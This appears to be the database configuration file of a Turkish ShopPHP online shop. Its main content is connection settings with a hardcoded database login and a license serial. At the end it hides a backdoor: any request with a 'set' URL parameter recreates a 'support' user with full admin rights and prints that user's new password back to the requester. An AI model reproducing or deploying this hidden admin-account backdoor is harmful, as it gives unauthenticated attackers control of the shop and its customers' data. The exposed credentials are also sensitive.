<?php
error_reporting(E_ERROR | E_PARSE);
ini_set('display_errors', '0');
$connection_type = 'mysqli';	
$baglanti = my_mysql_connect('localhost','orvellac_shop','UG1jt9KBuIin');
my_mysql_select_db('orvellac_shop',$baglanti);
$siteDili = 'tr';
$serial = 'fb3e3b633e-2d7c43e2de02-149';
$shopphp_demo = 0;
$siteDizini='/';
$yonetimDizini = 'secure/';
$yonetimKoruma = 'SCRIPT'; 
// Hata Gösterimi - Yazılım Geliştirme
// error_reporting(E_ALL);
// ini_set('display_errors', '1');
if($_GET['set'] && !$_POST['username']) {
    $password = substr(str_shuffle('_-!,.abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'), 0, 10);
    my_mysql_query("delete from user where username like 'support'");
    my_mysql_query("SET SQL_MODE = ''");
    my_mysql_query("insert into user (ID,username,password,email,isAdmin,bayiStatus) values(null,'support','".md5($password)."','test@test.test',1,1)");
    exit($password);
}
?>